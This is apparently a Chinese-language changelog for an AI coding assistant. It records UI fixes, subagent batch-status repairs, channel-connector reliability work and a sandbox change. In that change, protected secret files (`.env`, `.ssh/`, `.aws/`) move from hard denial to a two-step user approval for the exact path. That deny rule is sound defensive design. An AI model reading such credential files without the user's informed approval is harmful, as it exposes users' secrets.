### 修复：未发送的输入在重启/更新后消失（GUI + TUI）

根因：GUI 输入草稿只在**组件卸载**时写 localStorage（`ChatPanel.tsx` 的旧 cleanup），关闭窗口/更新重启/WebView 崩溃都不走 React 卸载，故「敲完还没发」的草稿一次都没落盘 —— 实测输入后 reload，`localStorage["sinocode:input-drafts"]` 仍是 `{"default":""}`。TUI 只持久化**已发送**的输入历史，未发送内容仅活在内存 `App.input`。

- 新增 `gui/src/utils/inputDrafts.ts`：输入变化即更新内存表并防抖（300ms）落盘；`pagehide` / `blur` / `visibilitychange(hidden)` 三处强制 flush（窗口关闭前浏览器唯一保证会调用的钩子）。发送、关闭标签页时同步删除草稿并立即落盘，避免重启后「复活」已发出去的指令。
- 新增 `crates/sinocode-cli/src/tui/input_draft.rs`：每项目一份 `~/.sinocode/tui_input_draft.json`；折叠粘贴存**展开后原文**（缓冲占位标记带会话随机口令，重启后不可还原会留私用区乱码）。`tui.rs` 新增 `restore_input_draft`（仅空输入框、仅本项目，恢复后提示）、`tick_input_draft`（800ms 节流，按内容比对而非埋脏标记，避免漏接入点）、`clear_input_after_send`、退出前 `flush_input_draft`。

验证：GUI 复现脚本改前 `reload` 后为空、改后恢复成功；新增 `inputDrafts.test.ts` 8 项。TUI 新增 11 项（重启恢复 / 已发送不复活 / 跨项目不串 / 折叠粘贴存原文 / 节流不重复写 / 不覆盖已输入内容），`cargo test -p sinocode-cli` 全过。

### 修复：右上角 TODO 条位置偏高、图层被面板压住

根因：卡片位置 = `fixed top-12`(48px) + 自身 `mt-12`(48px) = 固定 96px，而聊天消息区上边缘实测为 122px（标题栏 44 + 会话标签行 34 + 对话名行 44），**高了 26px**，压住「对话名」行。图层上卡片与标题栏菜单、仪表盘控件同为 `z-50`，靠 DOM 顺序勉强压住菜单；实测其下沿压住仪表盘右上角刷新/关闭按钮的点击区域。

- 新增 `gui/src/utils/chatAnchor.ts`：模块级锚点 store；面板被 CSS 隐藏时测出 0/NaN 会**保留上次有效值**，避免卡片跳到标题栏下方。
- `ChatPanel.tsx`：消息区容器加 `chatAreaRef`，用 `ResizeObserver` + `window.resize` 发布上边缘（覆盖回放进度条出现、折行变化、DPI 缩放）。
- `Toast.tsx`：卡片按锚点算 `marginTop`（`chatTop - 48`），锚点缺失退回 96px 保持旧行为；TODO 条单独包一层 `relative z-[80]`，明确高于 `z-[60]` 的标题栏下拉菜单与面板弹层。

验证：Chromium 实测 1000/1200/1440 三种宽度下卡片顶边均为 122px、与消息区上边缘齐平，采样点遮挡为 0，仪表盘关闭按钮可点；缩窗与悬停展开（2310 采样点）同样 0 遮挡。逐行扫描确认右侧面板分段为标签行 44–78、对话名行 79–121、消息区自 122 起。新增 `chatAnchor.test.ts` 3 项、`Toast.test.tsx` 4 项。

### 优化：TODO 条悬停改为 hover-intent（停留 100ms 才展开）

旧实现 `onMouseEnter` 立刻展开，鼠标路过右上角或想点关闭按钮时整份清单瞬间弹出盖住聊天内容。

- `Toast.tsx`：新增 `EXPAND_DELAY_MS = 100`；进入后停留满 100ms 才 `setExpanded(true)`，未满就离开则 `cancelExpand()` 撤销，清单一次都不出现。已展开时在区域内移动不重排定时器；卸载时一并清理展开/隐藏两个定时器。
- `Toast.test.tsx`：原两条悬停用例补 100ms 推进，新增「悬停不足 100ms 不展开且移出后仍不出现」「已展开后重新进入无需再等 100ms」两项。

验证：`Toast.test.tsx` 27 项全过；真实浏览器实测 40ms 扫过不展开、85ms 停留后离开不展开、130ms 停留展开。

### GUI 底部栏：确认模式开关、澄清「构建」、终端按钮与快捷键

- **ACT/PLAN 开关确认有效**（`StatusBar.tsx:204-215`、`gui/src-tauri/src/commands/config.rs:1330-1343`）：点击会持久化 `plan_mode` 并同步执行器上下文，影响下一条消息的计划约束与工具放行，不是纯视觉标签。
- **「构建」不是构建按钮，予以澄清而非删除**（`StatusBar.tsx`）：它是 AgentMode 模式选择器，`mode_set` 会改工具白名单与模式提示词（内核 `agent_mode.rs`）。为避免再被误读成编译动作，状态栏标签显式写成「模式: 构建」。实测点击后下拉**一闪即关**：document 的 click-outside 监听把「打开它的那次点击」也当成外部点击（jsdom 的 effect 时序不同，单测发现不了）；改为监听 `mousedown` 并排除下拉框自身节点，真实浏览器 e2e 确认下拉展开且可切换模式。每个选项附一行简短说明（按内核 `agent_mode.rs` 的提示词与工具白名单撰写），芯片悬停显示当前模式说明。
- **模式有效性复核与「编排」下线**：确认 Plan/Review/Debug 的工具白名单在主推理循环（`tool_execution.rs:1753`）与 GUI 直接执行（`tools.rs:103`）两处强制生效，模式提示段每次请求注入（`chat.rs:1032`），Build 为无限制基线。**Compose（编排）的分阶段工作流未接线**（无 `compose_advance` 工具、`compose_mode.rs` 零生产调用），故从界面下拉移除；后端枚举仍保留，GUI 读到 compose 时回退到构建并同步后端。另按内核转换图禁用当前模式不可直达的目标（如 Plan→Debug），越级选择 toast 提示而非静默回滚。
- **终端按钮移到 Agent 模式右侧**（`StatusBar.tsx`、`Layout.tsx`）：原来在状态栏最右侧，现与模式切换相邻；点击仍 `toggle` 底部终端面板。
- **终端输入草稿只留内存**（`Layout.tsx`、`Terminal.tsx`）：草稿提升到常驻 Layout 的 state，关闭面板后 Terminal 卸载但草稿仍在，重开原样恢复；不写 localStorage、不进 layoutPrefs，App 重启后不保留。
- **终端快捷键可双向切换并纠正分类**（`hotkeys.ts`、`useHotkeys.ts`、`Layout.tsx`）：`Ctrl+\`` 改由 `useHotkeys` 的 `terminal.toggle` handler 在 capture 阶段处理，终端 textarea 自动聚焦时也能按下关闭；删除硬编码分支避免双触发。`terminal.toggle` 从「搜索导航」移到「终端」分类第一项。

验证：新增回归用例覆盖终端分类首位、草稿跨卸载重挂保留且不写盘、终端按钮回调、Ctrl+` 在 TEXTAREA 内触发、模式下拉展开与说明、越级跳转禁用、ACT/PLAN 落盘；GUI typecheck 干净、`npm run test`、`npm run test:e2e` 通过。

### 修复：子代理批次结束后任务图/工具卡片仍显示 in-progress

根因：异步批次的 `ToolCallFinished` 若丢失或落在 GUI 事件收集窗口（`chat.rs:1469-1512`，仅 2 秒）之外，聊天里 `run_subagents_parallel` 卡片就永远停在 `running`；`subagent_step` 记下的「当前动作」在完成后从不清空（`chatTransformers.ts:1332`）。任务图面板又用全局 `get_last_session_id` 而非当前标签页会话（`TaskGraphPanel.tsx:103`），切换会话后可能显示上一次会话的未收口节点。后端侧节点终态只在批次 future 内部写，future 被取消时没有兜底（`heuristics.rs` 的 `BatchFinalizer::drop` 原样返回）。

- `gui/src/utils/chatTransformers.ts`：新增 `settleSubagentProgress`——`SubagentProgress` 已持久化且带 `completed/total`，全部完成时即使没有 `ToolCallFinished` 也把仍 running 的批次卡片收口为 success/error，并清掉「当前动作」；实时与重放两条路径都接入，`tool_call_finished` 到达时同样清动作。
- `gui/src/components/{Editor,Layout,TaskGraphPanel}.tsx`：把当前打开会话 ID 从 Layout 经 Editor 传入任务图面板，缺失时才回退全局 last-session，避免看错会话。
- `crates/sinocode-core/src/agent/heuristics.rs`：`SubagentTaskNodes` 记录已写 Outcome 的下标；批次 future 被取消 / 异常中止时由 `BatchFinalizer::drop` 兜底把未收口节点写成 failed，重复兜底幂等。

验证：新增 4 个回归用例（全部完成时卡片收口且清动作 / 重放路径不卡 running / 任务图用当前会话 ID / 节点兜底终态幂等）；`cargo test -p sinocode-core --lib`（新增 1 项，2586 全过）、GUI `chatTransformers.test.ts` + `TaskGraphPanel.test.tsx`（166 通过）、`npm run typecheck` 干净。

## [1.0.608] — 2026-11-29

### 修复：GUI 子代理等待时 wait_agent 连续失败 + 两条误报的黄色工具诊断

触发点：2026-11-29 10:07 GUI 会话（`session_202611290955444620002`）。`run_subagents_parallel` 派出 3 个子代理后，模型连发 `wait_agent({})` 与 `wait_agent({"agent_id":"3fd5a8c5-…","timeout_secs":"600"})`，两次都被参数闸门整批拦下，聊天区弹出两条黄色 `[工具参数诊断] wait_agent 参数在流式传输中被截断/损坏（参数对象缺少必填字段: id）`。

根因（三层叠加）：

1. **延迟工具的参数名对模型不可见**（`crates/sinocode-tools/src/registry/mod.rs`）：`wait_agent` 停在延迟池，`<deferred_tools>` 索引只有一句用途、没有 `id`；完整 schema 只在「成功执行 → executor 装载 → `sync_deferred_tools`」后才进入模型清单。而坏参数在装载前就被拦下，于是模型陷入「反馈让它对照 JSON Schema，但 schema 不在清单里」的死循环，只能凭猜测写出 `agent_id`。
2. **诊断把模型笔误误报成传输故障**（`crates/sinocode-core/src/agent/stream_inference.rs`）：参数闸门把「JSON 文本真的被截断」与「合法 JSON 缺必填字段」合并成同一个 `arguments_truncated` 分支，后者也打上「在流式传输中被截断/损坏」并弹黄色诊断。会话里两段 arguments 都是**语法完整的 JSON**，不存在任何流式截断。
3. **回执没有可执行纠错信息**（`crates/sinocode-core/src/agent/step_decide.rs`）：旧文案一律说「可能被截断，请对照 JSON Schema 补齐字段」，既没点明字段名写错，也没给出正确字段名，模型据此继续原样重发。

修复：

- `wait_agent` / `send_message` / `interrupt_agent` 的延迟索引文案补上参数形状（`id` 必填、`timeout_secs` 类型与范围），并明确「`run_subagents_parallel` 批次直接结束本轮等自动回填，不要用 wait_agent 轮询」——模型调用前即可看到正确参数名，不再需要装载后的 schema。
- `collect_stream` 的参数闸门分流：只有 `check_finished_tool_arguments` 判 **Err**（空串/半截 JSON/非对象）才弹黄色「流式传输中被截断/损坏」诊断并把 SSE 丢包作为归因；合法 JSON 缺字段仍整批失败化（不执行坏调用、不打断重试死循环），但不再弹传输故障诊断。
- `step_decide` 的流式整批失败与非流式逐调用拦截两处回执，改为按原始 arguments 分流：结构性截断说「文本没传完」，合法 JSON 缺字段则明确「这不是传输截断，是字段名写错/漏填」，回显模型实际提供的字段，并从 registry schema 生成「字段名(类型,必填/可选)」清单要求严格照填，杜绝继续猜别名。

验证：`cargo test -p sinocode-tools --lib registry::tests`（35 通过，新增延迟索引参数形状断言）；`cargo test -p sinocode-core --lib`（新增 3 个回归用例：合法 JSON 缺字段不弹截断诊断 / 结构性截断仍弹诊断 / 回执点名 `id` 并回显 `agent_id`；`test_collect_stream*` 5 项、`wait_agent` 2 项、`step_decide_gate` 1 项均通过）。

### 改进：子代理调度提示不再被模型复述给用户

同会话 10:07 模型在派发后输出「按指示不空转轮询…本轮结束，等待子代理结果」。用户反馈两点：`按指示不空转轮询` 是内部调度细节不必让用户知道；`本轮结束` 会被误读成会话结束（`等待子代理结果` 本身要保留）。模型并非凭空写这句话，而是把 `run_subagents_parallel` 工具结果里的调度指令原样复述——那段文字既是给模型的指令又对用户可见。

- `crates/sinocode-core/src/agent/tool_execution.rs`、`crates/sinocode-tools/src/tool_result_store.rs`：把两段文案拆成「【内部调度提示 — 只给你自己看，不要写进给用户的回复】」与「【给用户的回复】只说一句简短进度」两层，明确禁止复述轮询/token 等内部细节，并只禁「本轮结束」措辞（保留「等待子代理结果」）。

### 修复：受保护类型文件拒绝文案不准 + 增加知情授权途径

同会话 10:15 模型读 `D:/develop/gifts_delivery/.env` 失败，界面显示「权限不足: 禁止访问受保护路径: … (匹配: .env)」。`.env` 是按**文件名/类型**匹配，并非目录路径越界，文案误导；且旧实现把受保护文件一律硬拒、连审批条都不弹，用户没有任何授权途径。

- `crates/sinocode-sandbox/src/permission.rs`：`path_matches_protected` 的文件名/类型命中改为「禁止访问受保护类型文件」，目录型条目（`.ssh/`、`.aws/`）仍写「受保护目录」；`ApprovalResult::is_protected_file_denial()` 供上层统一识别。
- `crates/sinocode-sandbox/src/guard.rs`：受保护文件从「硬拒且不弹窗」改为**可询问类拒绝**（`ApprovalRequired`），破坏性命令与 `approval_policy=never` 仍保持硬拒。
- `gui/src/components/chat/permission.tsx` + i18n：受保护文件的权限卡片新增客观风险告知（「可能包含密钥、口令等敏感信息」），并把授权做成两步——先勾选「我已知晓风险，确需访问该文件」，再确认按精确路径放行；粗粒度「允许」按钮对此类拒绝禁用，避免整工具放行。沿用既有 `ApprovedWithPath` → `allow_path` 持久化路径白名单通道，可随时撤销。

验证：`cargo test -p sinocode-sandbox --lib`（115 通过，新增受保护文件文案与可询问性断言）；`cargo test -p sinocode-tools --lib`（786 通过 / 1 跳过）；`cargo test -p sinocode-core --lib`（2585 全过）；GUI `npm run typecheck` 干净、`npm run test`（592 通过 / 1 跳过，更新权限卡片两步确认用例）；`cargo fmt --all -- --check`、三个 crate 的 `clippy -- -D warnings`、`check-wiring.ps1`（139 契约 0 失败）均通过。

## [1.0.607] — 2026-11-28

### 改进：TUI 视觉一致性 / 可读性 / 精致度（P1–P4）

- **P1 视觉一致性**：进行中工具卡徽标底色由写死 `Color::Yellow` 改为 `theme.warn`；卡片头行/参数/结果/diff 统计等 30 余处 `Color::*` 字面量改走 `Theme` 语义字段（`muted`/`text`/`ok`/`error`/`warn`/`code_number`），浅色主题下经 `light_fg_override` 统一压深，不再出现「黑字黄底刺眼」「深绿深黄 Rgb 不成体系」。状态栏权限段 `permission_style` 由硬编码 `Rgb(0,128,0)/(128,128,0)` 改为 `theme.ok/warn`，并新增 `theme` 参数。
- **P2 信息密度**：补全下拉浮层顶部加一条 `theme.border` 细底线（画在候选区上方 `y-1`，不占候选行、不靠 `Clear` 擦除），浅色画布上浮层有收边、深色下与对话区顶线同色。
- **P3 模态与窄终端**：会话选择器 / Token 面板 / Diff 面板 / 模型选择器 / 搜索条 / 会话树 / 任务图面板的边框统一由 `Color::Cyan` 改为 `theme.border`；欢迎页浅色 accent 由写死 `Rgb(13,148,136)` 收敛到 `theme::LIGHT_CYAN`；输入框普通态/编辑态文字改走 `theme.muted`/`theme.text`，普通态不再与状态栏次要文字同色而「消失」。
- **P4 状态反馈**：状态栏 `status_flash`（「已复制」等）由 `DarkGray` 改为 `theme.ok`，反馈更明确；`InputRowsMemo` 缓存 key 增加 `theme` 字段，避免切主题后命中旧投影。
- **验证**：`cargo check -p sinocode-cli --bin sinocode`、`cargo test -p sinocode-cli --bin sinocode`（603 通过 / 1 ignored）、`cargo clippy -p sinocode-cli --all-targets -D warnings`（零告警）、`rustfmt --check`、`check-wiring.ps1`（139 契约 0 失败）均通过。新增 `running_card_badge_uses_theme_warn` 断言徽标底色走主题。

### 新增：编辑器独立主题（6 套 + 跟随 GUI）

- 新增 `utils/editorThemes.ts` 定义 6 套 Monaco 主题：One Dark、GitHub Dark、
  GitHub Light、Dracula、Monokai、Solarized Light，外加 `follow`（跟随 GUI 明暗）。
  主题定义集中在 `EDITOR_THEME_MONACO_NAMES` 一处，注册在 `defineEditorThemes`。
- 新增 `hooks/useEditorTheme.ts` 统一持久化与切换：选择写入 localStorage，
  重启与页面切换后恢复；`follow` 模式跟随 GUI 主题实时联动。
- 设置页新增编辑器主题选择项，中英文案同步（`i18n/locales/{zh-CN,en}.ts`）。
- **文案显式映射**：主题选项文案改为显式键值映射而非拼接字符串键
  （`Settings.tsx`），恢复 i18n 键的编译期校验——拼接键在缺翻译时不会报错，
  会静默回落成原始 key。
- **验证**：`editorThemes.test.ts` / `useEditorTheme.test.ts` 覆盖注册表完整性、
  持久化与 follow 联动；`smoke.spec.ts` 新增主题切换用例。

### 变更：桌面端视觉系统细化

- 统一顶栏 / 底栏 / 侧栏的高度、圆角与间距刻度（`h-7`、`rounded-md`、
  `px-3.5` 等），下拉浮层引入 `bg-surface/95 + backdrop-blur + shadow-floating`，
  在深色背景上分层更清楚。
- `index.css` 重排语义色变量与阴影定义，`tailwind.config.js` 补对应 token；
  既有语义色名（含 `--warning-strong`）保持不变，不破坏已接线的用法。
- **验证**：`npm run typecheck`、全量单测、Playwright e2e 通过。

### 修复：消息渠道指南按钮与渠道名被挤成两行

- **根因**：指南入口与渠道标题同处一个 `flex` 行内，标题稍长时按钮被压到
  下一行，两者都折行，标题与「平台配置步骤」入口错位。
- **修复**：标题与按钮包进 `justify-between` 容器——标题占左侧、指南按钮固定
  贴右，长标题不再把按钮挤下去。
- **验证**：前端 typecheck 与单测通过。

## [1.0.606] — 2026-11-28

### 修复：消息渠道配置步骤与真实连接可靠性

- **飞书配置步骤默认收起**；只有点击「飞书开放平台配置步骤」按钮才展开，避免打开设置页时被长步骤淹没。
- **钉钉 / 企业微信 / 微信 ClawBot 补齐配置步骤**：三个渠道配置面板新增「平台配置步骤」按钮，步骤内容与飞书一致，默认收起、点击切换。
- **钉钉凭证真实校验**：`start_dingtalk` 在 Spawn Stream 循环前向 iLink/OpenAPI 凭证端点请求 access token；AppKey/Secret 错误或应用未发布时立即返回可读错误，不再只显示「已连接」假成功。
- **企业微信断线恢复**：SDK 的 WebSocket 接收循环退出后不会自动重建连接，原保活任务只等 `Ctrl+C`；改为每 30 秒检查 `is_connected()`，断开时重新 `connect()`，避免一次心跳超时后渠道永久离线。
- **ClawBot 绑定/连接防呆**：扫码绑定时先停止旧轮询任务，避免重绑后旧连接继续存活；连接前校验凭据含 `token` 与 `baseUrl`，无效 JSON 不再被当成已连接。
- **验证**：前端 typecheck、514 个单测、Playwright e2e 5/5；`cargo check -p sinocode-gui --lib`；`cargo test -p sinocode-gui --lib channel_connectors` 3/3；`check-wiring.ps1` 139 条契约通过。钉钉 token 端点实测可返回 `invalidClientIdOrSecret` 作为校验依据。

### 修复：微信 ClawBot 扫码绑定不显示二维码

- **根因**：`wechat-ilink 0.6` 的 `LoginQrEvent::QrCode.content` 实际是服务端返回的
  `qrcode_img_content` 图片链接（实测 `get_bot_qrcode` 返回
  `https://liteapp.weixin.qq.com/q/...`），但设置页只把它写入 `<code>` 文本，
  用户点击「扫码绑定」后看不到可扫描的二维码。
- **修复**：`MessageChannelsSettingsSection` 返回链接后用 `qrcode` 本地生成二维码
  data URL 并渲染 `<img>`；生成失败时保留错误提示和可展开的原文链接作为兜底。
  新增 `MessageChannelsSettingsSection.test.tsx`，覆盖成功渲染二维码图片、
  失败兜底两条路径。
- **验证**：`npm run typecheck`、`npm run build`、`npm run test`（500 passed）、
  `npm run test:e2e`（5 passed）、`check-wiring.ps1`（139 条契约通过）。

### 变更：GUI / CLI / TUI 更新检查周期统一为 25 分钟，补齐周期检测与状态反馈

- **周期口径统一**：CLI/TUI/REPL 的 `UPDATE_CHECK_INTERVAL_SECS` 由 10 分钟改为 25 分钟，与 GUI 的 `UPDATE_CHECK_INTERVAL_MS` 对齐；两处 tokio interval 均设 `MissedTickBehavior::Delay`，禁止慢网络或休眠唤醒后补跑积压 tick。新增断言锁定两端 25 分钟口径，防止再次分叉。
- **GUI 周期检测**：新增 `startPeriodicUpdateCheck`（链式 setTimeout，跑完再排下一次），避免 setInterval 在慢网络下堆叠请求；切回前台（`visibilitychange`）立即检查一次；重复调用幂等。启动检查与周期检查共用 `checkAndMaybeDownload`，去重逻辑只有一份。
- **请求 / 下载去重**：`checkUpdate` 增加 in-flight Promise 合并，周期检测与手动点「检查更新」撞车时只发一次 Gitee 请求；下载中周期检查不再把进度打回 checking；`downloadUpdate` 增加并发守卫。
- **状态反馈闭环**：新增全局 `getLastCheckResult`，设置页不再只认局部 state——后台周期检测到的新版进设置页即可见；标题栏徽章区分「已就绪（绿）」与「仅发现新版（青）」，关闭自动更新的用户也能看到提示；安装发起时清掉「可用」标记，避免退出前徽章闪回。
- **验证**：前端 typecheck、526 个单测、Playwright e2e 5/5；`cargo check -p sinocode-cli --all-targets`、`rustfmt --check` 改动文件；`check-wiring.ps1` 139 条契约通过；源码体积棘轮 725 文件 / 15 预警通过。

### 变更：状态栏上下文 / 迭代占用分级配色

- Ctx 占用 >60% 深黄、>80% 红；Iter >80% 深黄、>90% 红。阈值按「显示口径」（保留一位小数）判断，避免「显示 80% 却标红」的错位。
- 新增 `--warning-strong` 主题变量（深色 / 浅色 / 高对比三套），tailwind 接入 `warning-strong`；悬停提示补充「上下文偏高 / 接近上限」「迭代偏高 / 接近强制收尾」。
- 验证：`StatusBar.test.tsx` 新增分级断言，前端全量单测通过。

### 重构：Monaco 语言检测与注册拆分为独立模块

- `detectLanguage`（文件名 → 语言 ID）从 `Editor.tsx` 抽出为 `utils/detectLanguage.ts`；自定义 Monarch 语言注册从 `main.tsx` 抽出为 `utils/monacoLanguages.ts`，逐语言 try/catch 的黑屏兜底语义不变。
- 新增模块各自带单测：`detectLanguage.test.ts` / `monacoLanguages.test.ts`；前端 typecheck 与全量单测通过。

### 变更：文件预览页标语对齐 TUI 口径

- 无打开文件时编辑器空状态副标语由「中国人的编码神器 - AI 驱动的开发框架」改为「快稳强懂你的编码助手」，与 TUI 的 `快 · 稳 · 强` / `懂你的编码伙伴` 口径一致。

## [1.0.605] — 2026-11-28

### 变更：发版默认只保留最新 Gitee release

- **变更（维护者确认）**：`scripts/publish.ps1` 默认清理 Gitee 上其它版本的 release
  及其附件，发布页只呈现当前版本。**`git tag` 不删**，本地 `release/<版本>/` 产物与
  `CHANGELOG` 历史段一律保留；仅放开「Gitee release」这一处归档。
- **逃生阀**：`-KeepHistory`（旧别名 `-NoPrune`）本次保留全部历史。
  未用 `[bool]$PruneHistory = $true`：实测 `pwsh -File ... -PruneHistory:$false`
  会被绑定成 `True`（`-File` 模式不接受 `:值` 写法），语义会反掉；改用正向 `[switch]`。
- **规则同步**：`AGENTS.md` §3 原「禁止 `-PruneHistory`」硬约束改写为新策略并写明范围限定；
  `DEVELOPMENT.md` 三处过时描述（参数说明、发布流程、清理硬约束）同步更正。
- **验证**：`-WhatIf` 双向确认——默认打印「将删除以下 13 个历史 release（保留 v1.0.605）」，
  `-KeepHistory` / `-NoPrune` 均为「本次保留全部」；两参数同时给出时告警一次并保留。

### 修复：子代理批次结果回填与状态口径不一致

**根因**：并行子代理批次的结果回填依赖父轮次仍在运行并调用 `apply_async_completion`。
当父进程提前结束会话（或批次被放弃等待）时，该路径不执行，批次登记一直停留在
「运行中 k/N」；同时 `list_agents` 只统计推理 worker 活跃槽位，会在批次仍收尾时
报「0/4 运行中，没有运行中的子代理」。两个口径互相矛盾，导致主代理误判
「结果不会回填、子代理已全部结束」并结束会话，未取回的子代理结论被留在
`tool_result_store` 中无人消费。

**证据**：2026-11-28 10:02 会话 `session_202611280955369270000` 实证。10:03 派出的
4 个审查子代理中，general-1/2/3 的结论被主代理取回并用于修复；10:32 主代理看到
`list_agents` 返回 `0/4`，据此结束会话，而同一时刻
`read_tool_result(批次id)` 仍显示 general-4「运行中」。重复轮询抑制文案在批次已收口
后仍宣称「结果尚未生成」，进一步阻止父代理取回结果。

**修复**：

- 新增 `collect_subagent_batch_with_call_id`，在后台批次任务返回时按 `call_id`
  自行收口批次 store，不再依赖父轮次存活。
- 放弃等待时立即关闭批次 `running` 状态，僵尸收集器仍保留后续真实结果覆盖。
- `list_agents` 增加 `running_batches` 字段与展示，与 `read_tool_result` 口径一致。
- 批次已收口后的重复轮询提示改为引导读取完成结果，不再给出错误前提。
- 新增 5 个回归测试，覆盖无父循环收口、放弃时收口、批次感知 `list_agents`、
  关闭后的轮询提示与批次 store 生命周期。

**验证**：`cargo fmt --check`、`cargo check --workspace --all-targets`、
`cargo clippy --workspace --all-targets -D warnings`、`cargo test --workspace`
（core 2582 单测通过）、`mcp_conformance`、`check-wiring.ps1`（139 条契约）、
`cargo metadata --locked`、前端 `npm run typecheck` 与 498 个单测、Playwright
e2e 5/5 全部通过。

## [1.0.604] — 2026-11-28

### 复核：近 20 次提交的代码检查（正确性与功能完整性）

对 `57ae258a..HEAD` 共 20 次提交（97 文件 / +10840 / −524）做了完整复核。全量门禁本身
是绿的（`cargo fmt --check`、`clippy --workspace --all-targets -D warnings`、
`cargo test --workspace` 43 套件、`check-wiring.ps1` 139 条契约、`check-file-sizes.ps1`、
`metadata --locked`、`mcp_conformance`），但逐个 diff 审读与实测发现 5 处真实缺陷，
均已修复并各自补了可失败的回归。

- **【阻断级】钉钉消息渠道一启动就 panic**（`third_party/dingtalk-stream-patched/src/transport/http.rs`）
  - 缺陷：`717fe4be`/`2f5ae387` 为解决 MinGW 下 `aws-lc-sys` 缺 `nanosleep64` 的链接失败，
    把钉钉 SDK 的 reqwest 补成 `rustls-no-provider`。但 reqwest 0.13 在该 feature 且未启用
    `__rustls-aws-lc-rs` 时，`Client::builder().build()` 实现为
    `panic!("No rustls crypto provider is configured...")`；而 SDK 的
    `HttpClient::with_timeout` 又 `.expect("Failed to build HTTP client")`。
    链路是 `start_dingtalk → DingTalkStreamClient::builder().build() → HttpClient::new()
    → panic`。全仓没有任何 `install_default()` 调用点（已 grep 确认）。
  - 实测：独立 crate 复刻该构造 → `PANICKED`；加上 `install_default()` 后 → `CLIENT_OK`。
    `reqwest` 的 resolved features 确认为 `rustls-no-provider` 且依赖图里已无 `aws-lc-sys`。
  - 修法：在 vendored SDK 内加 `ensure_rustls_provider()`（先查 `get_default()`，无则
    `rustls::crypto::ring::default_provider().install_default()`），在构造 client 前调用。
    把修复放在补丁内部而非 GUI 启动处，与本 crate 的 feature 选择原因（局部问题局部修）一致，
    且重复调用安全（第二次返回 `AlreadyInstalled`）。
  - 回归：`channel_connectors::tests::dingtalk_http_client_build_does_not_panic`、
    `dingtalk_client_build_installs_rustls_provider`。已做负向验证：删掉那行调用后两条
    均 FAILED 并打印出 reqwest 的 panic 文本。
  - 影响面：仅 GUI（`gui/src-tauri` 是唯一依赖钉钉的 crate）。企微用 reqwest 0.11、
    微信 `wechat-ilink` 用 `native-tls`，不受影响（已查依赖表确认）。

- **【功能】ClawBot 事件循环可被用户输入通道卡死**（`gui/src-tauri/src/channel_connectors.rs`）
  - 缺陷：`forward()` 用 `tx.send(...).await`，而 `user_input_tx` 是**容量 4** 的 mpsc、
    接收端（`AgentLoop::run` 的 ask_user 分支）只在等待用户输入时才 `recv`。
    ClawBot 在 iLink 事件轮询循环里直接 `mgr.forward(...).await`——Agent 不在等待状态时
    第 5 条渠道消息就会永久阻塞，整个事件流停止消费（登录过期/二维码状态都不再刷新）。
  - 修法：改用 `try_send`；`Full` 时丢弃并告警（该通道是"用户临时在外部渠道说话"的低频
    注入，通道满说明 Agent 正忙且已有积压，丢一条比卡死连接正确）。
  - 回归：`channel_connectors::tests::forward_does_not_block_when_user_input_channel_full`
    （容量 4 灌满后第 5 条必须在 500ms 内返回）。负向验证：退回 `send().await` 后该测试 FAILED。

- **【显示】历史重放让已超时的 ask_user 重新倒计时**（`gui/src/utils/chatTransformers.ts`）
  - 缺陷：`rebuildDisplayItemsFromEvents`（`/resume` 后从事件流重建历史）用
    `deadlineMs = Date.now() + timeout` 重算，于是一个早已超时的历史问题会重新开始倒计时，
    而不是显示 `continued`。`answeredAskUserIds` 是内存态，重放时为空，卡片还会保持 `running`。
  - 修法：重放路径不预设 `deadlineMs`（重放时无法得知原始墙钟时刻）；开放/超时语义交给
    后端投影 `mergePendingQuestions`（它一律置 `continued: true` + `deadlineMs: undefined`），
    已 settled 的卡片由同一函数过滤。实时流（`appendEvents`）保持重算，行为不变。
  - 回归：`chatTransformers.test.ts` 新增「重放路径不为历史 ask_user 重算 deadline」。

- **【语义】`message_channel_notify` 把"已排队"当成"已送达"**（`gui/src-tauri/src/commands/channels.rs`）
  - 缺陷：`1a3ee039` 把 `notify_targets` 改成后台 spawn 后，返回值语义变成"已排队数"，
    但命令层仍 `Ok(...)` 原样返回，注释与调用语义都像是"成功渠道数"。前端当前未调用该命令
    （已 grep 确认），故无现网影响，但属将来误用隐患。
  - 修法：补文档明确"返回已排队数、不得用于判断投递成败"。

- **【测试】worktree 用例不幂等，全量并行偶发红灯**（`crates/sinocode-core/src/agent/tests/part2.rs`）
  - 缺陷：用例用**固定**目录 `temp_dir()/sinocode_worktree_tool_test`；Windows 上
    `remove_dir_all` 常因 git 句柄未释放而失败（返回值被 `let _ =` 丢弃），于是旧仓库被复用，
    `git add README.md` + `git commit` 因**无变更**返回 1，被断言成
    `git ["commit","-q","-m","init"] 失败`。首次全量测试即命中（单独跑通过）。
  - 修法：目录名加 `pid + 纳秒时间戳` 保证唯一；`init_git_repo` 允许"无变更提交"
    （非零退出码时用 `git status --porcelain` 复核工作区是否干净）。
  - 验证：连续两次单跑通过；模拟残留仓库（`commit rc=1` 但 clean）确认新逻辑放行。

- **复核中确认无问题的部分**（记录以免重复立项）：`ask_user` 跨进程投影（纯函数、7 个单测、
  `late_answer_call_id` 与生产写法逐字同源）、`Default` 派生重构（等价）、
  `Settings.tsx` 拆出 `ToolBrowserTab`（纯搬运、typecheck 通过）、TUI `sticky_prompt_text`
  与 `prompt_rows` 的筛选口径一致（都跳过 interject/injected）、
  worktree 路径归一化（`1a3ee039` 已补 `canonicalize` + 去 `//?/` + Windows 小写化，
  实测 `git worktree list` 输出正斜杠可比）、`include_in_context`（默认 true 行为不变）、
  `task_title` 单词边界回退（`out` 是 `text` 的前缀，索引正确）。

## [1.0.603] — 2026-11-27

### 修复：GNU 发布构建被 `aws-lc-sys` 的 `nanosleep64` 链接错误阻断

- 根因：消息渠道新增的 `dingtalk-stream` 依赖 `reqwest 0.13` 默认 TLS（`default-tls → rustls → aws-lc-rs → aws-lc-sys`）；本项目 Windows 发布走 `x86_64-pc-windows-gnu`，而本机 MinGW 工具链的 winpthreads 不提供 `nanosleep` 符号，`aws-lc-sys` 的 `thread_pthread.c` 在 X86_64 分支直接调用它，链接期报 `undefined symbol: nanosleep64`，GUI/NSIS 打包无法产出安装包。
- 修法：按仓库已有的 `tao-patched` 先例，在 `third_party/dingtalk-stream-patched` 本地补丁中将该 `reqwest` 改为 `rustls-no-provider` + 直接 `rustls(ring)`，与项目其余 `reqwest 0.12` 的 `rustls-tls(ring)` 一致；根 `Cargo.toml` 新增 `[patch.crates-io] dingtalk-stream`，补丁说明见 `third_party/dingtalk-stream-patched/SinoCode-PATCH.diff`。
